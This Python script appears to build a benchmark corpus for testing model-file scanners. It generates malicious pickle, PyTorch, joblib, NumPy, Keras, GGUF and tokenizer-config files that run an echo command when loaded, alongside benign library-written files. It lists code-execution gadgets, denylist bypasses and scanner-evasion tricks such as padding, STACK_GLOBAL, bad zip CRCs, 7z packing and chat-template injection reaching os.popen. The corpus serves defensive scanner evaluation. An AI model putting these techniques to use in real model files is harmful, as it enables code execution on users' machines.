"""Build the benchmark corpus: files that attack whoever loads them, and ordinary files that must pass.

    pip install torch numpy scikit-learn joblib pandas safetensors py7zr
    python benchmark/make_corpus.py OUT_DIR

Every file is made here, from public techniques, so anyone can rebuild the
same corpus and re-run every scanner on it. Nothing is downloaded.

The malicious files are real: loading one runs its payload. The payload is
harmless on purpose (it echoes a marker string), so a mistake while handling
the corpus costs nothing. Do not load them anyway.

Benign files are written by the real libraries (torch.save, joblib.dump,
numpy.save...), because a scanner that blocks ordinary files is not usable.
"""

from __future__ import annotations

import bz2
import gzip
import io
import json
import lzma
import pickle
import struct
import sys
import zipfile
import zlib
from collections import OrderedDict
from pathlib import Path

CMD = "echo modeloath-benchmark-harmless-payload"
CASES: list[dict] = []


def case(out: Path, name: str, data: bytes, kind: str, group: str, technique: str, reference: str = "") -> None:
    (out / name).write_bytes(data)
    CASES.append({"file": name, "kind": kind, "group": group, "technique": technique, "reference": reference})


# ------------------------------------------------------------------ pickle building blocks


def call(module: str, name: str, arg: str = CMD, stop: bool = True) -> bytes:
    """Protocol 2 pickle that imports module.name and calls it with one string."""
    raw = arg.encode()
    body = b"\x80\x02c" + f"{module}\n{name}\n".encode() + b"X" + struct.pack("<I", len(raw)) + raw + b"\x85R"
    return body + (b"." if stop else b"")


def short(text: str) -> bytes:
    raw = text.encode()
    return b"\x8c" + bytes([len(raw)]) + raw


def stack_global(module: str, name: str, arg: str = CMD) -> bytes:
    """Protocol 4: the import is assembled from strings on the stack (STACK_GLOBAL)."""
    return b"\x80\x04" + short(module) + short(name) + b"\x93" + short(arg) + b"\x85R."


class Payload:
    def __reduce__(self):
        import os

        return os.system, (CMD,)


def zip_checkpoint(pickle_bytes: bytes, storages: dict[str, bytes] | None = None, prefix: str = "archive/") -> bytes:
    """The layout torch.save writes: data.pkl, data/<key>, version, byteorder."""
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as zf:
        zf.writestr(prefix + "data.pkl", pickle_bytes)
        zf.writestr(prefix + "byteorder", "little")
        for key, data in (storages or {}).items():
            zf.writestr(f"{prefix}data/{key}", data)
        zf.writestr(prefix + "version", "3\n")
    return buffer.getvalue()


# Callables that run code, load another pickle, or reach the network or the
# file system when called from a pickle. From CPython, NumPy, PyTorch, pandas
# and joblib; several are the published bypasses of import denylists.
GADGETS = [
    ("os", "system", "the textbook payload"),
    ("posix", "system", "os.system under its real module name on Linux"),
    ("nt", "system", "os.system under its real module name on Windows"),
    ("subprocess", "Popen", "start a process"),
    ("subprocess", "check_output", "start a process"),
    ("builtins", "exec", "run Python source"),
    ("builtins", "eval", "evaluate Python source"),
    ("builtins", "__import__", "import any module"),
    ("importlib", "import_module", "import any module"),
    ("runpy", "run_path", "run a Python file"),
    ("pty", "spawn", "start a shell"),
    ("timeit", "timeit", "runs its argument as code"),
    ("cProfile", "run", "runs its argument as code"),
    ("profile", "run", "runs its argument as code"),
    ("pdb", "run", "runs its argument as code"),
    ("trace", "Trace.run", "runs its argument as code"),
    ("bdb", "Bdb.run", "runs its argument as code"),
    ("doctest", "debug_script", "runs its argument as code"),
    ("code", "InteractiveInterpreter.runsource", "runs its argument as code"),
    ("pip", "main", "installs packages"),
    ("ensurepip", "_run_pip", "installs packages"),
    ("webbrowser", "open", "opens a URL"),
    ("urllib.request", "urlopen", "network access"),
    ("socket", "create_connection", "network access"),
    ("shutil", "rmtree", "deletes a folder"),
    ("ctypes", "CDLL", "loads a native library"),
    ("marshal", "loads", "builds code objects"),
    ("types", "FunctionType", "builds functions from code objects"),
    ("pickle", "loads", "unpickles a second, unscanned pickle"),
    ("_pickle", "loads", "unpickles a second, unscanned pickle"),
    ("torch", "load", "unpickles a second, unscanned file"),
    ("torch.serialization", "load", "unpickles a second, unscanned file"),
    ("torch.hub", "load", "downloads and runs a repository"),
    ("joblib", "load", "unpickles a second, unscanned file"),
    ("pandas", "read_pickle", "unpickles a second, unscanned file"),
    ("pandas.io.pickle", "read_pickle", "unpickles a second, unscanned file"),
    ("numpy", "load", "unpickles a second, unscanned file"),
    ("numpy.testing._private.utils", "runstring", "runs its argument as code"),
    ("numpy.distutils.exec_command", "exec_command", "start a process"),
    ("logging.config", "dictConfig", "instantiates any class by name"),
    ("asyncio.unix_events", "_UnixSubprocessTransport._start", "start a process (denylist submodule bypass)"),
    ("asyncio.subprocess", "create_subprocess_shell", "start a process"),
    ("multiprocessing.util", "spawnv_passfds", "start a process"),
    ("distutils.spawn", "spawn", "start a process"),
    ("zipimport", "zipimporter", "imports code from an archive"),
]


def malicious(out: Path) -> None:
    import numpy as np
    import torch

    for module, name, what in GADGETS:
        file = f"gadget__{module}.{name}.pkl".replace("_UnixSubprocessTransport._start", "start")
        case(out, file, call(module, name), "malicious", "gadgets", f"{module}.{name}: {what}")

    # --- a real torch.save with a payload next to real weights
    buffer = io.BytesIO()
    torch.save({"weights": torch.zeros(4, 4), "extra": Payload()}, buffer)
    case(
        out, "torch_checkpoint_with_payload.pt", buffer.getvalue(), "malicious", "containers",
        "torch.save of real weights plus an object whose __reduce__ runs a command",
    )  # fmt: skip
    case(
        out, "torch_checkpoint_other_folder_name.pt", zip_checkpoint(call("os", "system"), prefix="my_model_v2/"), "malicious",
        "containers", "zip checkpoint whose top folder is not 'archive'",
    )  # fmt: skip
    case(out, "sklearn_style.joblib", call("os", "system"), "malicious", "containers", "payload in a .joblib file")
    for label, packed in (
        ("zlib", zlib.compress(call("os", "system"))),
        ("gzip", gzip.compress(call("os", "system"))),
        ("bz2", bz2.compress(call("os", "system"))),
        ("xz", lzma.compress(call("os", "system"))),
    ):
        case(
            out, f"compressed_{label}.joblib", packed, "malicious", "containers",
            f"payload in a {label}-compressed pickle, as joblib.dump(compress=...) writes",
        )  # fmt: skip
    array = np.empty(1, dtype=object)
    array[0] = Payload()
    buffer = io.BytesIO()
    np.save(buffer, array, allow_pickle=True)
    case(
        out,
        "object_array.npy",
        buffer.getvalue(),
        "malicious",
        "containers",
        "NumPy object array: np.load(allow_pickle=True) runs it",
    )
    buffer = io.BytesIO()
    np.savez(buffer, weights=np.zeros(4), extra=array)
    case(out, "object_array.npz", buffer.getvalue(), "malicious", "containers", "NumPy .npz holding an object array")

    # --- evasions: the payload is the textbook one, the wrapping is the trick
    evade = "evasions"
    case(
        out, "broken_after_payload.pkl", call("os", "system", stop=False) + b"\xff\xff garbage", "malicious", evade,
        "the stream breaks right after the payload ran, so a scanner that gives up on errors sees nothing",
        "nullifAI, ReversingLabs 2025",
    )  # fmt: skip
    case(
        out, "payload_named.bin", call("os", "system"), "malicious", evade,
        "plain pickle under a PyTorch extension", "CVE-2025-10155",
    )  # fmt: skip
    case(
        out,
        "payload_named.txt",
        b"cos\nsystem\n(S'" + CMD.encode() + b"'\ntR.",
        "malicious",
        evade,
        "protocol 0 pickle named .txt",
    )
    case(out, "payload_named.png", call("os", "system"), "malicious", evade, "pickle named like an image")
    case(out, "payload_no_extension", call("os", "system"), "malicious", evade, "pickle with no extension")
    case(
        out, "stack_global.pkl", stack_global("os", "system"), "malicious", evade,
        "import assembled on the stack (STACK_GLOBAL) instead of written as GLOBAL",
    )  # fmt: skip
    memo = (
        b"\x80\x04" + short("os") + b"\x94" + short("system") + b"\x94" + short("torch") + short("FloatStorage") + b"00"
        b"h\x00h\x01\x93" + short(CMD) + b"\x85R."
    )
    case(
        out, "stack_global_from_memo.pkl", memo, "malicious", evade,
        "module and name fetched from the memo, with harmless-looking strings pushed and popped in between",
    )  # fmt: skip
    case(
        out, "dunder_chain.pkl", stack_global("builtins", "str.__class__.__base__.__subclasses__", ""), "malicious", evade,
        "walks from a harmless builtin to every loaded class through __dunder__ attributes",
    )  # fmt: skip
    case(
        out, "second_pickle.pkl", pickle.dumps({"weights": [1, 2, 3]}, protocol=2) + call("os", "system"), "malicious", evade,
        "an innocent pickle followed by a second one with the payload (legacy torch files are read this way)",
    )  # fmt: skip
    padding = b"\x80\x02B" + struct.pack("<I", 8 * 1024 * 1024) + bytes(8 * 1024 * 1024) + b"0"
    case(
        out, "payload_after_8mb_padding.pkl", padding + call("os", "system")[2:], "malicious", evade,
        "8 MiB of padding before the payload, past the size some scanners read",
    )  # fmt: skip
    case(
        out, "submodule_of_denied_package.pkl", call("asyncio.unix_events", "_UnixSubprocessTransport._start"), "malicious",
        evade, "a submodule of a denied package, missed by exact-name denylists", "CVE-2025-10157",
    )  # fmt: skip

    good = zip_checkpoint(call("os", "system"))
    index = good.index(b"cos\nsystem")
    crc_broken = bytearray(good)
    # Flip the stored CRC of data.pkl in its local header (offset 14) and in the central directory.
    local = good.index(b"PK\x03\x04")
    crc_broken[local + 14] ^= 0xFF
    central = good.index(b"PK\x01\x02")
    crc_broken[central + 16] ^= 0xFF
    assert index > 0
    case(
        out, "zip_with_bad_crc.pt", bytes(crc_broken), "malicious", evade,
        "zip checkpoint whose checksum is wrong: PyTorch loads it anyway, Python's zipfile refuses to read it",
        "CVE-2025-10156",
    )  # fmt: skip
    try:
        import py7zr

        buffer = io.BytesIO()
        with py7zr.SevenZipFile(buffer, "w") as archive:
            archive.writestr(call("os", "system"), "archive/data.pkl")
        case(
            out, "packed_as_7z.pt", buffer.getvalue(), "malicious", evade,
            "checkpoint packed with 7z instead of zip, which scanners cannot open", "nullifAI, ReversingLabs 2025",
        )  # fmt: skip
    except ImportError:
        print("py7zr not installed: skipping the 7z case")

    # --- formats that are not pickles
    other = "other formats"
    lambda_layer = {
        "class_name": "Sequential",
        "config": {
            "layers": [{"module": "keras.layers", "class_name": "Lambda", "config": {"function": {"class_name": "__lambda__"}}}]
        },
    }
    get_file = {
        "class_name": "Sequential",
        "config": {
            "layers": [
                {
                    "module": "keras.layers",
                    "class_name": "Dense",
                    "config": {
                        "activation": {
                            "module": "keras.utils",
                            "class_name": "function",
                            "config": "get_file",
                            "registered_name": "function",
                        }
                    },
                }
            ]
        },
    }
    for name, config, technique, reference in (
        ("keras_lambda.keras", lambda_layer, "Keras model with a Lambda layer", ""),
        ("keras_safe_mode_bypass.keras", get_file, "Keras config that calls a function outside its layers", "CVE-2025-8747"),
    ):
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w") as zf:
            zf.writestr("config.json", json.dumps(config))
            zf.writestr("metadata.json", json.dumps({"keras_version": "3.10.0"}))
        case(out, name, buffer.getvalue(), "malicious", other, technique, reference)

    ssti = "{{ cycler.__init__.__globals__.os.popen('" + CMD + "').read() }}"

    def gguf_string(text: str) -> bytes:
        raw = text.encode()
        return struct.pack("<Q", len(raw)) + raw

    gguf = (
        b"GGUF" + struct.pack("<IQQ", 3, 0, 1) + gguf_string("tokenizer.chat_template") + struct.pack("<I", 8) + gguf_string(ssti)
    )
    case(
        out,
        "chat_template_injection.gguf",
        gguf,
        "malicious",
        other,
        "GGUF chat template that reaches os.popen",
        "JFrog GGUF-SSTI",
    )
    out.joinpath("hf_repo").mkdir(exist_ok=True)
    case(
        out, "hf_repo/tokenizer_config.json", json.dumps({"chat_template": ssti}).encode(), "malicious", other,
        "tokenizer_config.json chat template that reaches os.popen",
    )  # fmt: skip


def benign(out: Path) -> None:
    import joblib
    import numpy as np
    import pandas as pd
    import torch
    from safetensors.torch import save_file
    from sklearn.ensemble import RandomForestClassifier
    from sklearn.linear_model import LogisticRegression
    from sklearn.pipeline import make_pipeline
    from sklearn.preprocessing import StandardScaler

    torch.manual_seed(0)
    rng = np.random.default_rng(0)
    model = torch.nn.Sequential(torch.nn.Linear(8, 16), torch.nn.ReLU(), torch.nn.Linear(16, 4))
    optimizer = torch.optim.Adam(model.parameters())
    x, y = rng.normal(size=(60, 5)), rng.integers(0, 2, size=60)

    def torch_bytes(obj, **kwargs) -> bytes:
        buffer = io.BytesIO()
        torch.save(obj, buffer, **kwargs)
        return buffer.getvalue()

    def joblib_bytes(obj, **kwargs) -> bytes:
        buffer = io.BytesIO()
        joblib.dump(obj, buffer, **kwargs)
        return buffer.getvalue()

    def numpy_bytes(save, *args, **kwargs) -> bytes:
        buffer = io.BytesIO()
        save(buffer, *args, **kwargs)
        return buffer.getvalue()

    files = {
        "torch_state_dict.pt": (torch_bytes(model.state_dict()), "torch.save(model.state_dict())"),
        "torch_training_checkpoint.pt": (
            torch_bytes({"epoch": 3, "model": model.state_dict(), "optimizer": optimizer.state_dict()}),
            "torch.save of a training checkpoint with optimizer state",
        ),
        "torch_legacy_format.pt": (
            torch_bytes(model.state_dict(), _use_new_zipfile_serialization=False),
            "torch.save in the legacy (pre-1.6) format",
        ),
        "torch_state_dict.bin": (
            torch_bytes(OrderedDict(model.state_dict())),
            "state dict under the .bin name Hugging Face uses",
        ),
        "torch_whole_model.pt": (torch_bytes(model), "torch.save(model): the whole module object, not only weights"),
        "sklearn_random_forest.joblib": (
            joblib_bytes(RandomForestClassifier(n_estimators=5, random_state=0).fit(x, y)),
            "joblib.dump of a scikit-learn random forest",
        ),
        "sklearn_pipeline_compressed.joblib": (
            joblib_bytes(make_pipeline(StandardScaler(), LogisticRegression()).fit(x, y), compress=3),
            "joblib.dump(compress=3) of a scikit-learn pipeline",
        ),
        "sklearn_logistic.pkl": (pickle.dumps(LogisticRegression().fit(x, y)), "pickle.dumps of a scikit-learn model"),
        "pandas_dataframe.pkl": (pickle.dumps(pd.DataFrame({"a": [1, 2, 3], "b": ["x", "y", "z"]})), "pickled pandas DataFrame"),
        "numpy_array.npy": (numpy_bytes(np.save, rng.normal(size=(16, 16))), "np.save of a float array"),
        "numpy_arrays.npz": (numpy_bytes(np.savez, a=np.arange(10), b=rng.normal(size=4)), "np.savez of two arrays"),
        "plain_dict.pkl": (pickle.dumps({"labels": ["cat", "dog"], "threshold": 0.5}), "pickle of plain Python values"),
    }
    for name, (data, technique) in files.items():
        case(out, name, data, "benign", "benign", technique)
    save_file({k: v.detach() for k, v in model.state_dict().items()}, str(out / "weights.safetensors"))
    CASES.append(
        {"file": "weights.safetensors", "kind": "benign", "group": "benign", "technique": "safetensors file", "reference": ""}
    )
    ordinary = "{% for m in messages %}{{ '<|' + m['role'] + '|>' + m['content'] }}{% endfor %}"
    out.joinpath("hf_repo_ok").mkdir(exist_ok=True)
    case(
        out, "hf_repo_ok/tokenizer_config.json", json.dumps({"chat_template": ordinary, "bos_token": "<s>"}).encode(), "benign",
        "benign", "tokenizer_config.json with an ordinary chat template",
    )  # fmt: skip


def main() -> None:
    out = Path(sys.argv[1])
    out.mkdir(parents=True, exist_ok=True)
    malicious(out)
    benign(out)
    (out / "corpus.json").write_text(json.dumps(CASES, indent=1), encoding="utf-8")
    kinds = [c["kind"] for c in CASES]
    print(f"wrote {len(CASES)} files to {out}: {kinds.count('malicious')} malicious, {kinds.count('benign')} benign")


if __name__ == "__main__":
    main()
